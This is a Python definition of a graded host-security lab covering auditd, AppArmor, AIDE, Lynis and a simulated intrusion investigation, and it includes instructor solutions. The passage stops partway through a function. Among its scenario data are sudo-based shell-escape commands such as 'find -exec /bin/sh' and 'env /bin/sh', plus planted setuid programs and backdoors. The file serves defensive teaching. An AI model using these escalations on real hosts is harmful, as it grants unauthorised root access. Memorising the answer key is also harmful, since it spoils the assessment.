"""A host that watches itself: audit rules, AppArmor profiles, file integrity, a security audit, an intrusion to read.

Seven machines on one network, one per part and ``vault``, the machine that keeps what a host must not keep alone.  Each one
is a small Debian 13 with a **kernel of its own** (User Mode Linux, ``lib/uml.py``, image ``storage13``): the audit, the
AppArmor profiles and the kernel settings belong to the kernel, which the machines of a host share.  *Connect* opens a
session of ``admin``, who becomes root with ``sudo``: the audit then knows who works (``auid``).

- ``audit``: three rules for auditd (a file, a directory without the noise of a service, what people run as root), the
  retention of the log, then a day of work to read (part 1); the log sent to ``vault``, the rules locked (bonuses);
- ``confine``: a small web service with three flaws, to confine with an AppArmor profile (part 2); a profile of its own for
  its helper program (bonus);
- ``integrity``: AIDE, its reference kept on ``vault``, then a week in which somebody changes a program and makes the local
  reference again (part 3); a check every night (bonus);
- ``posture``: a report of Lynis, four findings to repair, two tests to leave out for good (part 4);
- ``breach``: the audit log and the AIDE report of the night of an intrusion, then the clean-up (part 5);
- ``refused``: a service stopped by its own profile, which has three faults (part 6).

Points: part 1 = 22, part 2 = 24, part 3 = 20, part 4 = 16, part 5 = 22, part 6 = 14 (118), bonuses 6 (remote log), 4 (nightly
check), 4 (profile of the helper) and 3 (locked rules).

Each instance draws (rule 16) the names, the addresses, the accounts and their numbers, the keys of the rules, who does what
during the day, the program changed in the week, four findings among eight and two tests to leave out among five, the whole
intrusion (account, address, way to root, files, order), three faults of a profile among five.

The rules are judged by the events that they would record (``lib/audit_rules.py``), the profiles by what the service still
does and by what its flaws still give (``lib/host_security.py``), never by their text.  Two states play what the students
look at: ``office_day`` (part 1) and ``quiet_week`` (part 3); played from outside, they leave no script with the answers.
``restart_part1`` to ``restart_part6`` give one machine back.  ``final`` (and one ``solve_...`` state per part and per bonus)
applies the reference solution; every question ends with its solution, shown to the instructor only.

Written in English first, its French in ``_TRANSLATIONS['fr']``.
"""

import base64
import gzip
import hashlib
import random
import re
import secrets
import time
from dataclasses import dataclass
from typing import Dict, List, Tuple

import audit_rules
import host_security as hs
import uml
from audit_rules import UNSET, Event
from ips import random_ipv4networks, random_ips_from_topology
from ssh import generate_ed25519_keypair, public_key_blob
from SRE import params
from SRE.lib_sre import Data0, NetScheme0, Grade0, sre_state, make_tr, no_tr, hint, instructor, info_subtitle, info_toc
from SRE.params import sre_docker_image
from sysadmin import marked_cmd, parse_marked, parse_snapshot, same, stat_cmd

default_language = "en"
tr = make_tr(default_language)

title = tr("A host that watches itself: audit, AppArmor, file integrity",
           fr="Un hôte qui se surveille lui-même : audit, AppArmor, intégrité des fichiers")
lab_version = "1.0"
allow_self_grade = True
no_mark_on_self_grade = True
delay_between_self_grade = 30
eval_interval_without_exam_mode = 300
eval_before_exit = True
allow_save_restore = True
allow_user_states = True              # the two scenarios, and "Start part N again" (restart_partN)

IMAGE = sre_docker_image("storage13")
MACHINES = ("vault", "audit", "confine", "integrity", "posture", "breach", "refused")
TOPOLOGY = {"lan": {machine: 0 for machine in MACHINES}}
PARTS = {1: "audit", 2: "confine", 3: "integrity", 4: "posture", 5: "breach", 6: "refused"}

# ---------------------------------------------------------------------------
# what is drawn (no name is that of an account, a command or a file of the guest)
# ---------------------------------------------------------------------------

PEOPLE = ("alice", "bruno", "chloe", "david", "elena", "farid", "gloria", "hugo", "irene", "jonas", "karim", "louise")
SERVICES = ("atlas", "cobalt", "dune", "ember", "fable", "garnet", "iris", "juno", "kelp", "lumen", "maple", "nimbus", "onyx",
            "pebble", "quartz", "umber", "willow", "zephyr", "orchid", "tundra")
TREES = ("payroll", "contracts", "medical", "grades", "claims", "tenders", "patents", "lawsuits")
PAPERS = ("january", "february", "march", "april", "may", "june", "july", "august", "september", "october", "november", "december")
CONF_KEYS = ("conf-change", "settings", "conf-write", "config")
TREE_KEYS = ("records", "private-files", "confidential", "file-access")
ROOT_KEYS = ("as-root", "root-commands", "privileged", "root-exec")
HELPERS = ("summarize", "digest-of", "describe", "abstract-of", "outline-of")
PROGRAMS = ("backup-db", "rotate-keys", "send-invoice", "make-report", "sync-stock", "check-disks", "close-month",
            "print-labels", "clean-temp", "export-orders")
HOSTS = ("store-a1.example", "store-b2.example", "store-c3.example", "store-d4.example", "store-e5.example")   # one length
SETUID_NAMES = ("disk-usage", "seek-logs", "run-later", "list-shares")
BACKDOORS = ("quota-sync", "log-shipper", "time-check", "cert-renew", "mail-relay-check", "font-cache-fix")
UNITS = ("system-health", "network-tuning", "hw-monitor", "session-cleaner", "usage-stats")
ADMIN_TOOLS = ("mirror-status", "snapshot-list", "queue-length", "license-count")

# programs that change a file as root: how, on the file {f} with the number {n}
CONF_TOOLS = {
    "/usr/bin/sed": "sudo sed -i 's/^workers = .*/workers = {n}/' {f}",
    "/usr/bin/tee": "echo '# {n}' | sudo tee -a {f} > /dev/null",
    "/usr/bin/cp": "sed 's/^workers = .*/workers = {n}/' {f} > new.conf; sudo cp new.conf {f}; rm new.conf",
    "/usr/bin/dd": "echo '# {n}' | sudo dd of={f} oflag=append conv=notrunc status=none",
    "/usr/bin/perl": "sudo perl -pi -e 's/^workers = .*/workers = {n}/' {f}",
}
READ_TOOLS = ("cat", "head", "tail", "sha256sum", "tac", "od")                       # all of coreutils
# what is run in a root shell, on the account {who}
ROOT_TOOLS = {
    "/usr/bin/chage": "chage -M 9999 {who}",
    "/usr/sbin/usermod": "usermod -c temporary {who}",
    "/usr/bin/gpasswd": "gpasswd -a {who} users",
    "/usr/sbin/groupmod": "groupmod -n helpers interns",
}

# Lynis: the findings (its test, what the policy asks), and the tests that do not apply here
PASSWORD_AGE, UMASK, KERNEL, BANNER, PROTOCOLS, DRIVER, MODES, AUDITD = (
    "AUTH-9286", "AUTH-9328", "KRNL-6000", "BANN-7130", "NETW-3200", "USB-1000", "FILE-7524", "ACCT-9628")
FINDINGS = (PASSWORD_AGE, UMASK, KERNEL, BANNER, PROTOCOLS, DRIVER, MODES, AUDITD)
KERNEL_SETTINGS = {
    "kernel.kptr_restrict": 2, "kernel.dmesg_restrict": 1, "kernel.sysrq": 0, "kernel.yama.ptrace_scope": 1,
    "fs.protected_fifos": 2, "fs.protected_regular": 2, "dev.tty.ldisc_autoload": 0, "kernel.core_uses_pid": 1,
    "net.ipv4.conf.all.log_martians": 1, "net.ipv4.conf.all.send_redirects": 0, "net.ipv4.conf.all.accept_redirects": 0,
}
BANNER_TEXT = "This system is private property. Access is restricted to authorized users, and every access is logged."
PROTOCOL_NAMES = ("dccp", "sctp", "rds", "tipc")
CRON_DIRS = ("/etc/cron.d", "/etc/cron.daily", "/etc/cron.weekly")
LEFT_OUT = ("FILE-6310", "DEB-0880", "HRDN-7230", "PKGS-7420", "LOGG-2154", "AUTH-9230")

# the ways to root of the intrusion: a forgotten rule of sudo, or a program left setuid
SUDO_RULE, SETUID = "sudo", "setuid"
SUDO_TOOLS = {
    "/usr/bin/find": ("find", "/tmp", "-maxdepth", "0", "-exec", "/bin/sh", ";"),
    "/usr/bin/env": ("env", "/bin/sh"),
    "/usr/bin/flock": ("flock", "-u", "/", "/bin/sh"),
    "/usr/bin/nice": ("nice", "/bin/sh"),
    "/usr/bin/timeout": ("timeout", "7d", "/bin/sh"),
    "/usr/bin/setarch": ("setarch", "x86_64", "/bin/sh"),
}
KEY_FILE, BACKDOOR, UNIT = "key", "program", "unit"

REFERENCE = "/var/lib/aide/aide.db"
AIDE_CONF = "/etc/aide/aide.conf"
VAULT_REFERENCE = "/srv/references/integrity.db"
ORIGINALS = "/srv/originals"
NEWS = "/home/admin/news-of-the-week.txt"
WEEK_MARK = "/var/lib/misc/week-played"
EVIDENCE = "/srv/evidence"
KEY_PATH = "/home/admin/.ssh/id_ed25519"
RULES_FILE = "/etc/audit/rules.d/50-host.rules"
LOCK_FILE = "/etc/audit/rules.d/99-lock.rules"
NIGHTLY = "aide-nightly"
NIGHTLY_LOG = "/var/log/aide-nightly.log"
NIGHTLY_SCRIPT = "/usr/local/sbin/aide-nightly"
REMOTE_MARK = "evaluation-"
FUNCTIONS = ("page", "document", "note", "summary")        # of a service (host_security.service_cmds)

# ---------------------------------------------------------------------------
# Data
# ---------------------------------------------------------------------------


@dataclass(kw_only=True, slots=True)
class Data(Data0):
    seed: str
    people: List[str]
    uids: Dict[str, int]
    admin_private: str
    admin_public: str
    # part 1
    audit_service: str
    tree: str
    key_conf: str
    key_tree: str
    key_root: str
    log_mib: int
    log_files: int
    conf_by: str
    conf_tool: str
    read_by: str
    read_file: str
    root_by: str
    root_tool: str
    # part 2
    web: str
    web_port: int
    web_helper: str
    web_tools: List[str]
    secret_path: str
    # part 3
    shop: str
    site: str
    programs: List[str]
    changed_program: str
    setuid_program: str
    clients: int
    # part 4
    findings: List[str]
    left_out: List[str]
    max_days: int
    min_days: int
    kernel: List[str]
    # part 5
    night: int                  # 22:00 of the evening before, seconds since 1970
    stolen: str
    keeper: str
    intruder_address: str
    noise_address: str
    way: str
    way_tool: str               # the program that gave root
    order: List[str]
    backdoor: str
    unit: str
    keeper_tool: str
    keeper_conf: str
    keeper_public: str
    intruder_public: str
    stolen_salt: str
    stolen_password: str
    # part 6
    stopped: str
    stopped_port: int
    stopped_helper: str
    stopped_tools: List[str]
    faults: List[str]
    # bonuses
    remote_port: int
    nightly: str                # HH:MM

    @classmethod
    def generate(cls):
        rnd = random.SystemRandom()
        services = iter(rnd.sample(SERVICES, len(SERVICES)))
        helpers = iter(rnd.sample(HELPERS, len(HELPERS)))
        people = rnd.sample(PEOPLE, 6)
        numbers = rnd.sample(range(1002, 1080), len(people))
        tree, secret = rnd.sample(TREES, 2)
        programs = rnd.sample(PROGRAMS, 6)
        conf_by, read_by, root_by = rnd.sample(people[:4], 3)
        stolen, keeper = rnd.sample(people, 2)
        way = rnd.choice((SUDO_RULE, SETUID))
        evening = ((int(time.time()) - 8 * 3600) // 86400 - 1) * 86400 + 22 * 3600      # the last night that is over
        admin_private, admin_public = generate_ed25519_keypair("admin")
        data = cls(
            seed=secrets.token_hex(8), people=people, uids=dict(zip(people, numbers)),
            admin_private=admin_private, admin_public=admin_public,
            audit_service=next(services), tree=tree, key_conf=rnd.choice(CONF_KEYS), key_tree=rnd.choice(TREE_KEYS),
            key_root=rnd.choice(ROOT_KEYS), log_mib=rnd.choice((4, 5, 6, 10, 12, 16, 20)), log_files=rnd.randint(7, 12),
            conf_by=conf_by, conf_tool=rnd.choice(tuple(CONF_TOOLS)), read_by=read_by,
            read_file=f"{rnd.choice(PAPERS)}-{rnd.randrange(100, 999)}.txt", root_by=root_by, root_tool=rnd.choice(tuple(ROOT_TOOLS)),
            web=next(services), web_port=rnd.randrange(8100, 8900), web_helper=next(helpers),
            web_tools=sorted(rnd.sample(tuple(hs.TOOLS), 2)), secret_path=f"/srv/{secret}/{rnd.choice(PAPERS)}-{rnd.randrange(100, 999)}.csv",
            shop=next(services), site=next(services), programs=programs, changed_program=programs[0], setuid_program=programs[1],
            clients=rnd.randrange(210, 390, 10),
            findings=rnd.sample(FINDINGS, 4), left_out=rnd.sample(LEFT_OUT, 2), max_days=rnd.choice((90, 120, 150, 180)),
            min_days=rnd.randint(1, 7), kernel=rnd.sample(tuple(KERNEL_SETTINGS), 3),
            night=evening, stolen=stolen, keeper=keeper,
            intruder_address=f"203.0.113.{rnd.randint(2, 250)}", noise_address=f"198.51.100.{rnd.randint(2, 250)}",
            way=way, way_tool=rnd.choice(tuple(SUDO_TOOLS)) if way == SUDO_RULE else f"/usr/local/bin/{rnd.choice(SETUID_NAMES)}",
            order=rnd.sample((KEY_FILE, BACKDOOR, UNIT), 3), backdoor=rnd.choice(BACKDOORS), unit=rnd.choice(UNITS),
            keeper_tool=rnd.choice(ADMIN_TOOLS), keeper_conf=next(services),
            keeper_public=generate_ed25519_keypair(f"{keeper}@office")[1],
            intruder_public=generate_ed25519_keypair(f"{keeper}@backup")[1],
            stolen_salt=secrets.token_hex(4), stolen_password=f"{rnd.choice(PAPERS)}{rnd.randrange(10, 99)}",
            stopped=next(services), stopped_port=rnd.randrange(81, 110), stopped_helper=next(helpers),
            stopped_tools=sorted(rnd.sample(tuple(hs.TOOLS), 2)), faults=rnd.sample(hs.FAULTS, 3),
            remote_port=rnd.randrange(6100, 6900), nightly=f"0{rnd.randint(1, 5)}:{rnd.randrange(5, 60, 5):02d}",
        )
        data.nets.lan = random_ipv4networks([24], from_private_network=True)[0]
        random_ips_from_topology(data, TOPOLOGY)
        return data

    def ip(self, machine: str) -> str:
        return str(getattr(self.ips, machine).ip)

    @property
    def watched_conf(self) -> str:
        return f"/etc/{self.audit_service}.conf"

    @property
    def web_service(self) -> hs.Service:
        return hs.Service(self.web, self.web_port, self.web_helper, tuple(self.web_tools))

    @property
    def stopped_service(self) -> hs.Service:
        return hs.Service(self.stopped, self.stopped_port, self.stopped_helper, tuple(self.stopped_tools),
                          notes=f"/srv/{self.stopped}/notes")

    @property
    def old_notes(self) -> str:
        return f"/var/lib/{self.stopped}"

    @property
    def backdoor_path(self) -> str:
        return f"/usr/local/sbin/{self.backdoor}"

    @property
    def unit_path(self) -> str:
        return f"/etc/systemd/system/{self.unit}.service"

    @property
    def key_file(self) -> str:
        return f"/home/{self.keeper}/.ssh/authorized_keys"

    @property
    def intruder_files(self) -> List[str]:
        """What the intruder wrote, in the order of the night."""
        return [{KEY_FILE: self.key_file, BACKDOOR: self.backdoor_path, UNIT: self.unit_path}[kind] for kind in self.order]


def _rnd(d, salt: str) -> random.Random:
    return random.Random(f"{d.seed}:{salt}")


def _sha(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()


def utc(when: float, form: str = "%Y-%m-%d %H:%M:%S") -> str:
    return time.strftime(form, time.gmtime(when))


# ---------------------------------------------------------------------------
# what every machine has
# ---------------------------------------------------------------------------


def _write(files: Dict[str, str], mode: int = 0o644, owner: str = "root:root") -> str:
    return "".join(uml.write_file(path, content, mode, owner) for path, content in files.items())


def base_script(d, machine: str) -> str:
    """The network, the account admin (its key opens ``vault``), and auditd at work with the rules of Debian: none."""
    hosts = "".join(f"{d.ip(m)} {m}\n" for m in MACHINES)
    script = (uml.network_script({"eth0": [f"{d.ip(machine)}/24"]}, hosts=hosts)
              + "useradd -m -s /bin/bash -u 1000 admin\n" + _write({"/etc/sudoers.d/admin": "admin ALL=(ALL:ALL) NOPASSWD: ALL\n"}, 0o440)
              + "rm -rf /etc/update-motd.d\n"           # its scripts are run as root at each login: noise in every audit
              + "install -d -m 700 -o admin -g admin /home/admin/.ssh\n"
              + _write({KEY_PATH: d.admin_private}, 0o600, "admin:admin") + _write({KEY_PATH + ".pub": d.admin_public + "\n"}, 0o644, "admin:admin")
              # the guests are born with the same host keys: that of vault is known
              + "echo \"vault $(cut -d ' ' -f 1,2 /etc/ssh/ssh_host_ed25519_key.pub)\" > /etc/ssh/ssh_known_hosts\n")
    if machine == "vault":
        script += _write({"/home/admin/.ssh/authorized_keys": d.admin_public + "\n"}, 0o600, "admin:admin")
    if machine != "posture" or AUDITD not in d.findings:
        script += "systemctl enable -q auditd audit-rules 2> /dev/null\nsystemctl start auditd\n"
    return script


def _people(d, names) -> str:
    return "".join(f"useradd -m -s /bin/bash -u {d.uids[name]} {name}\n" for name in names)


# ---------------------------------------------------------------------------
# part 1
# ---------------------------------------------------------------------------


def staff(d) -> List[str]:
    """Those who work on ``audit``."""
    return d.people[:4]


def papers(d) -> List[str]:
    """The files of the directory to watch, the one that is read in the day among them."""
    rnd = _rnd(d, "papers")
    others = [f"{name}-{rnd.randrange(100, 999)}.txt" for name in rnd.sample([p for p in PAPERS if not d.read_file.startswith(p)], 4)]
    return sorted([d.read_file, *others])


def watched_conf_text(d) -> str:
    return f"# {d.audit_service}: settings\nworkers = 4\ndirectory = /srv/{d.tree}\nevery = 20\n"


def given_audit(d) -> str:
    rnd = _rnd(d, "audit")
    service, tree = d.audit_service, f"/srv/{d.tree}"
    program = (f"#!/bin/sh\n# {service}: keeps the index of {tree} up to date\nwhile :; do\n"
               f"    wc -c {tree}/*.txt > {tree}/.index.new && mv {tree}/.index.new {tree}/.index\n    sleep 20\ndone\n")
    unit = (f"[Unit]\nDescription=Index of {tree}\n\n[Service]\nUser={service}\nExecStart=/usr/local/bin/{service}\n\n"
            "[Install]\nWantedBy=multi-user.target\n")
    return (_people(d, staff(d)) + f"groupadd interns\ngroupadd {d.tree}\nuseradd -r -s /usr/sbin/nologin {service}\n"
            + "".join(f"usermod -aG {d.tree} {name}\n" for name in [*staff(d), service])
            + _write({"/etc/sudoers.d/staff": "".join(f"{name} ALL=(ALL:ALL) NOPASSWD: ALL\n" for name in staff(d))}, 0o440)
            + _write({d.watched_conf: watched_conf_text(d)})
            + f"install -d -m 2770 -g {d.tree} {tree}\n"
            + "".join(uml.write_file(f"{tree}/{name}", f"{name[:-4]}: {rnd.randrange(1000, 9999)}\n", 0o640, f"root:{d.tree}")
                      for name in papers(d))
            + _write({f"/usr/local/bin/{service}": program}, 0o755) + _write({f"/etc/systemd/system/{service}.service": unit})
            + f"systemctl daemon-reload\nsystemctl enable -q --now {service}\n")


def rules_text(d) -> str:
    return (f"-w {d.watched_conf} -p wa -k {d.key_conf}\n"
            f"-a always,exit -F arch=b64 -F dir=/srv/{d.tree} -F perm=rwa -F auid>=1000 -F auid!=unset -k {d.key_tree}\n"
            f"-a always,exit -F arch=b64 -S execve,execveat -F euid=0 -F auid>=1000 -F auid!=unset -k {d.key_root}\n")


def solve_audit(d) -> str:
    return (_write({RULES_FILE: rules_text(d)}, 0o640)
            + f"sed -i -e 's/^max_log_file = .*/max_log_file = {d.log_mib}/' -e 's/^num_logs = .*/num_logs = {d.log_files}/' /etc/audit/auditd.conf\n"
            + "augenrules --load > /dev/null 2>&1 || true\nsystemctl restart auditd\n")


def solve_locked(d) -> str:
    return _write({LOCK_FILE: "-e 2\n"}, 0o640) + "augenrules --load > /dev/null 2>&1 || true\n"


# rules that were locked before are in the files only: a reboot loads them
REBOOT_IF_LOCKED = (f"{uml.TOOL_PATH} run \"auditctl -s | grep -q 'enabled 2'\" || exit 0; {uml.TOOL_PATH} stop && {uml.TOOL_PATH} start")


def day_script(d) -> str:
    """A day of work on ``audit``: real sessions over ssh, with a key that lasts as long as the script."""
    rnd = _rnd(d, "day")
    tree = f"/srv/{d.tree}"
    others = [name for name in papers(d) if name != d.read_file]
    who = rnd.choice([name for name in staff(d) if name != d.root_by])
    sessions = [
        (d.conf_by, CONF_TOOLS[d.conf_tool].format(f=d.watched_conf, n=rnd.randrange(5, 60))),
        (d.read_by, f"{rnd.choice(READ_TOOLS)} {tree}/{d.read_file}"),
        (d.root_by, f"echo '{ROOT_TOOLS[d.root_tool].format(who=who)}' | sudo sh"),
    ]
    for name in staff(d):                                   # what the others do all day
        quiet = [f"cat {tree}/{rnd.choice(others)}", f"grep workers {d.watched_conf}", "uptime"]
        if name != d.root_by:
            quiet.append(rnd.choice((f"sudo cat {d.watched_conf}", "sudo journalctl -n 1 -q --no-pager", "sudo ls /root", "sudo id")))
        sessions.append((name, "; ".join(rnd.sample(quiet, len(quiet)))))
    rnd.shuffle(sessions)
    lines = "".join(f"visit {name} {base64.b64encode(command.encode()).decode()}\n" for name, command in sessions)
    return ("k=$(mktemp -d)\nssh-keygen -q -t ed25519 -N '' -f $k/id\n"
            f"for u in {' '.join(staff(d))}; do\n"
            "    install -d -m 700 -o $u -g $u /home/$u/.ssh\n    cp $k/id.pub /home/$u/.ssh/authorized_keys\n"
            "    chown $u:$u /home/$u/.ssh/authorized_keys\ndone\n"
            "visit() {\n    timeout 15 ssh -tt -i $k/id -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \\\n"
            f"        $1@{d.ip('audit')} \"$(echo $2 | base64 -d)\" < /dev/null > /dev/null 2>&1 || true\n}}\n"
            + lines
            + f"for u in {' '.join(staff(d))}; do rm -f /home/$u/.ssh/authorized_keys; done\nrm -rf $k\n"
            "getent group interns > /dev/null || groupmod -n interns helpers\n")


def day_events(d) -> Dict[str, Tuple[List[Event], List[Event]]]:
    """For each of the three rules, the events to record under its key, and those that must not be."""
    first, second = d.uids[staff(d)[0]], d.uids[staff(d)[1]]
    conf, tree, paper = d.watched_conf, f"/srv/{d.tree}", f"/srv/{d.tree}/{d.read_file}"
    daemon = 995
    return {
        "conf": ([Event("openat", conf, "w", auid=first, uid=0), Event("openat", conf, "w", auid=UNSET, uid=0),
                  Event("rename", conf, "w", auid=second, uid=0), Event("fchmodat", conf, "a", auid=second, uid=0),
                  Event("fchownat", conf, "a", auid=1000, uid=0)],
                 [Event("openat", conf, "r", auid=first, uid=first), Event("openat", "/etc/hosts", "w", auid=first, uid=0)]),
        "tree": ([Event("openat", paper, "r", auid=first, uid=first), Event("openat", paper, "w", auid=second, uid=second),
                  Event("openat", paper, "r", auid=second, uid=0), Event("unlinkat", paper, "w", auid=1000, uid=0),
                  Event("openat", f"{tree}/new.txt", "w", auid=first, uid=first)],
                 [Event("openat", paper, "r", auid=UNSET, uid=daemon), Event("rename", f"{tree}/.index", "w", auid=UNSET, uid=daemon),
                  Event("openat", f"{tree}/.index.new", "w", auid=UNSET, uid=daemon), Event("openat", "/etc/hosts", "r", auid=first, uid=first)]),
        "root": ([Event("execve", "/usr/bin/id", "x", auid=first, uid=0, exe="/usr/bin/id"),
                  Event("execve", "/usr/sbin/usermod", "x", auid=1000, uid=0, exe="/usr/sbin/usermod"),
                  Event("execve", "/usr/bin/sudo", "x", auid=second, uid=second, euid=0, exe="/usr/bin/sudo")],
                 [Event("execve", "/usr/bin/id", "x", auid=first, uid=first, exe="/usr/bin/id"),
                  Event("execve", "/usr/bin/wc", "x", auid=UNSET, uid=0, exe="/usr/bin/wc"),
                  Event("execve", "/usr/bin/wc", "x", auid=UNSET, uid=daemon, exe="/usr/bin/wc")]),
    }


def rules_right(d, rules) -> Dict[str, bool]:
    """Which of the three rules record what they must, under their key, and nothing more under it."""
    keys = {"conf": d.key_conf, "tree": d.key_tree, "root": d.key_root}
    return {name: all(keys[name] in rules.keys(event) for event in wanted)
            and not any(keys[name] in rules.keys(event) for event in unwanted)
            for name, (wanted, unwanted) in day_events(d).items()}


def solve_remote_vault(d) -> str:
    return ("sed -i '/tcp_listen_port/d' /etc/audit/auditd.conf\n"
            f"echo 'tcp_listen_port = {d.remote_port}' >> /etc/audit/auditd.conf\nsystemctl restart auditd\n")


def solve_remote_audit(d) -> str:
    return ("sed -i 's/^active = .*/active = yes/' /etc/audit/plugins.d/au-remote.conf\n"
            f"sed -i -e 's/^remote_server = .*/remote_server = vault/' -e 's/^port = .*/port = {d.remote_port}/' /etc/audit/audisp-remote.conf\n"
            "systemctl restart auditd\n")


# ---------------------------------------------------------------------------
# parts 2 and 6: two services
# ---------------------------------------------------------------------------


def documents(d, service: hs.Service) -> Dict[str, str]:
    """The documents of a service; the last one is in a directory below."""
    rnd = _rnd(d, f"documents:{service.name}")
    names = rnd.sample(PAPERS, 4)
    texts = {f"{name}.txt": "".join(f"{rnd.choice(HELPERS)} {word} {rnd.randrange(100, 9999)}\n" for word in rnd.sample(PAPERS, rnd.randint(3, 7)))
             for name in names[:3]}
    return {**texts, f"archive/{names[3]}.txt": f"kept since {names[3]}\nnumber {rnd.randrange(1000, 9999)}\n"}


def front_page(service: hs.Service) -> str:
    return f"Welcome to {service.name}.\n"


def secret_text(d) -> str:
    return f"name;salary\n{d.people[0]};{_rnd(d, 'secret').randrange(2000, 5000)}\n"


def given_confine(d) -> str:
    service = d.web_service
    return ("systemctl enable -q --now apparmor 2> /dev/null\n"
            + hs.install_service(service, documents(d, service), front_page(service)) + _write({d.secret_path: secret_text(d)}))


def given_refused(d) -> str:
    service = d.stopped_service
    script = hs.install_service(service, documents(d, service), front_page(service)) + _write({d.secret_path: secret_text(d)})
    if hs.MOVED in d.faults:
        script += f"install -d -o {service.name} -g {service.name} {d.old_notes}\n"
    local = hs.render_local(service) if hs.DENIED in d.faults else "# Site-specific additions and overrides.\n"
    return script + hs.confine(service, hs.render_profile(service, d.faults, old_notes=d.old_notes), local)


def solve_confine(d, helper_profile: bool = False) -> str:
    return hs.confine(d.web_service, hs.render_profile(d.web_service, helper_profile=helper_profile))


def solve_refused(d) -> str:
    return hs.confine(d.stopped_service, hs.render_profile(d.stopped_service), "# Site-specific additions and overrides.\n")


# ---------------------------------------------------------------------------
# part 3
# ---------------------------------------------------------------------------


def program_text(d, name: str, changed: bool = False) -> str:
    """A program of ``/usr/local/bin``; *changed*: the one of the intruder, as long to the byte."""
    rnd = _rnd(d, f"program:{name}")
    host, other = rnd.sample(HOSTS, 2)
    steps = "".join(f'echo "{name}: step {i} of 3, {rnd.randrange(1000, 9999)}"\n' for i in range(1, 4))
    return f"#!/bin/sh\n# {name}: run every evening\nserver={other if changed else host}\n{steps}echo \"sent to $server\"\n"


def shop_files(d, after_the_week: bool = False) -> Dict[str, str]:
    """The settings of the shop; one of them is changed in the week, by somebody who had the right to."""
    clients = d.clients if after_the_week else 100
    return {f"/etc/{d.shop}/{d.shop}.conf": f"name = {d.shop}\nmax_clients = {clients}\n",
            f"/etc/{d.shop}/mail.conf": f"from = shop@{d.shop}.example\nretry = {_rnd(d, 'mail').randint(3, 9)}\n",
            f"/etc/{d.shop}/users.conf": "".join(f"{name} = seller\n" for name in d.people[:3])}


def site_files(d) -> Dict[str, str]:
    return {f"/srv/{d.site}/index.html": f"<h1>{d.site}</h1>\n", f"/srv/{d.site}/contact.html": f"<p>contact@{d.site}.example</p>\n"}


def program_paths(d) -> List[str]:
    return [f"/usr/local/bin/{name}" for name in d.programs]


def watched_files(d) -> List[str]:
    """Every file that the reference must hold."""
    return [*program_paths(d), *shop_files(d), *site_files(d)]


def noisy_dirs(d) -> List[str]:
    return [f"/srv/{d.site}/cache", f"/srv/{d.site}/sessions"]


CONF_START = f"""# where the reference is read, and where a new one is written
database_in=file:{REFERENCE}
database_out=file:{REFERENCE}.new

# the rules: what is watched, and which attributes of it (man 5 aide.conf)
"""


def aide_conf(d) -> str:
    cache, sessions = noisy_dirs(d)
    return (CONF_START + "Full = p+u+g+s+m+sha256\n"
            f"/usr/local/bin Full\n/etc/{d.shop} Full\n/srv/{d.site} Full\n!{cache}\n!{sessions}\n")


def given_integrity(d) -> str:
    rnd = _rnd(d, "integrity")
    cache, sessions = noisy_dirs(d)
    made = d.night - rnd.randrange(40, 200) * 86400
    noise = (f"#!/bin/sh\n# the cache and the sessions of the site {d.site}\nn=0\nwhile :; do\n    n=$(((n + 1) % 5))\n"
             f"    date > {cache}/page-$n.html\n    date > {sessions}/visitor-$n\n    sleep 15\ndone\n")
    unit = "[Unit]\nDescription=The web site\n\n[Service]\nExecStart=/usr/local/sbin/site-cache\n\n[Install]\nWantedBy=multi-user.target\n"
    return (_write({f"/usr/local/bin/{name}": program_text(d, name) for name in d.programs}, 0o755)
            + _write({**shop_files(d), **site_files(d)}) + f"touch -d @{made} {' '.join(watched_files(d))}\n"
            + f"mkdir -p {cache} {sessions} /var/lib/aide\n" + _write({"/usr/local/sbin/site-cache": noise}, 0o755)
            + _write({"/etc/systemd/system/site-cache.service": unit, AIDE_CONF: CONF_START})
            + "systemctl daemon-reload\nsystemctl enable -q --now site-cache\n")


def given_vault(d) -> str:
    return ("install -d -o admin -g admin /srv/references\n"
            + _write({f"{ORIGINALS}/{name}": program_text(d, name) for name in d.programs}, 0o755))


def week_script(d) -> str:
    """A week on ``integrity``: the site lives, a colleague changes a setting and says so, somebody else changes a program
    without its size nor its date, gives a right to another one, and makes the local reference again."""
    changed, setuid = f"/usr/local/bin/{d.changed_program}", f"/usr/local/bin/{d.setuid_program}"
    conf = f"/etc/{d.shop}/{d.shop}.conf"
    news = (f"{utc(d.night - 3 * 86400, '%A')}: max_clients raised to {d.clients} in {conf}, asked by the shop.\n"
            "Nothing else was changed on this machine this week.\n")
    return (f"date -r {changed} +%s > /tmp/.when\n" + _write({changed: program_text(d, d.changed_program, changed=True)}, 0o755)
            + f"touch -d @$(cat /tmp/.when) {changed}\nrm /tmp/.when\nchmod 4755 {setuid}\n"
            + _write({conf: shop_files(d, after_the_week=True)[conf]})
            + _write({NEWS: news}, 0o644, "admin:admin") + f"touch {WEEK_MARK}\n"
            + f"if [ -f {REFERENCE} ]; then\n    t=$(mktemp -d)\n"
            f"    grep -vE '^[[:space:]]*(database_|report_|gzip_dbout)' {AIDE_CONF} > $t/conf\n"
            "    (echo database_out=file:$t/db; echo gzip_dbout=no; cat $t/conf) > $t/aide.conf\n"
            f"    aide --config $t/aide.conf --init > /dev/null 2>&1 && cat $t/db > {REFERENCE} || true\n    rm -rf $t\nfi\n")


WEEK_NOT_PLAYED = (f"The week did not begin: vault has no reference of this machine in {VAULT_REFERENCE},\n"
                   "or it does not hold the programs of /usr/local/bin as they are now.\nFinish the first question of the part, "
                   "then apply the state again.\n")


def reference_is_sound(d, reference: Dict[str, Dict[str, str]]) -> bool:
    """Whether a reference holds every file to watch, the programs as they were delivered."""
    return (all(hs.watched(reference.get(path)) for path in watched_files(d))
            and all(reference[f"/usr/local/bin/{name}"].get("sha256") == hs.aide_hash(program_text(d, name)) for name in d.programs))


def _ssh(command: str) -> str:
    return f"{command} -q -o BatchMode=yes -i {KEY_PATH}"


SEND_REFERENCE = (f"aide --config {AIDE_CONF} --init > /dev/null\nmv {REFERENCE}.new {REFERENCE}\n"
                  + _ssh("scp") + f" {REFERENCE} admin@vault:{VAULT_REFERENCE}\n")


def solve_integrity(d) -> str:
    """The reference, the week, then the repair and the new reference; whatever was done before."""
    changed, setuid = f"/usr/local/bin/{d.changed_program}", f"/usr/local/bin/{d.setuid_program}"
    repair = _ssh("scp") + f" admin@vault:{ORIGINALS}/{d.changed_program} {changed}\nchmod 755 {changed} {setuid}\n"
